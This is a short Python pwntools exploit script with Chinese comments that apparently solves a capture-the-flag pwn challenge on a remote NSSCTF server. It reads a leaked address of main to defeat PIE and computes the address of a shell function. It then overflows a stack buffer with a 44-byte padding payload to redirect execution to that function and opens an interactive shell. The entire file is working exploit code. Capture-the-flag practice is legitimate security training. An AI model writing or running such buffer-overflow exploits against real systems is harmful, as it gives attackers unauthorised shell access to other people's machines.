from pwn import *

p = remote('node7.anna.nssctf.cn', '24911')
# 我们要接收这次运行的main运行地址
# 转成 16 进制
p.recvuntil('OHHH!,give you a gift!\n')
_main = int(p.recvline().strip(), 16)
# _main - 0x770 动态 - 静态
pie = _main - 0x770
# shell 真实地址
_shell = pie + 0x80F
# 40 + 4 + shell 真实地址
payload = flat(b'a' * 44, _shell)
p.sendline(payload)
p.interactive()